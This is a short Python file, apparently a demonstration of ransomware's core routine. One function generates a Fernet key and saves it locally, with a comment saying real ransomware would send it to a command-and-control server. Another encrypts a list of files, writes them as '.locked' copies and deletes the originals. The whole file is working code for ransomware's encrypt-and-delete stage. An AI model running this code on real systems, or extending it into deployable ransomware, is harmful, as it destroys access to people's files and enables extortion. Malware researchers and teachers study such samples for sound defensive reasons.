from cryptography.fernet import Fernet
import os

def generate_key(key_path):
    """Generate and save encryption key — in real ransomware this goes to C2"""
    key = Fernet.generate_key()
    with open(key_path, 'wb') as f:
        f.write(key)
    print(f"[KEY] Key saved to {key_path}")
    return key

def encrypt_files(file_list, key):
    """Encrypt each file and rename it with .locked extension"""
    fernet = Fernet(key)
    for filepath in file_list:
        with open(filepath, 'rb') as f:
            original_data = f.read()
        encrypted_data = fernet.encrypt(original_data)
        locked_path = filepath + '.locked'
        with open(locked_path, 'wb') as f:
            f.write(encrypted_data)
        os.remove(filepath)  # delete original
        print(f"[ENC] {os.path.basename(filepath)} → .locked")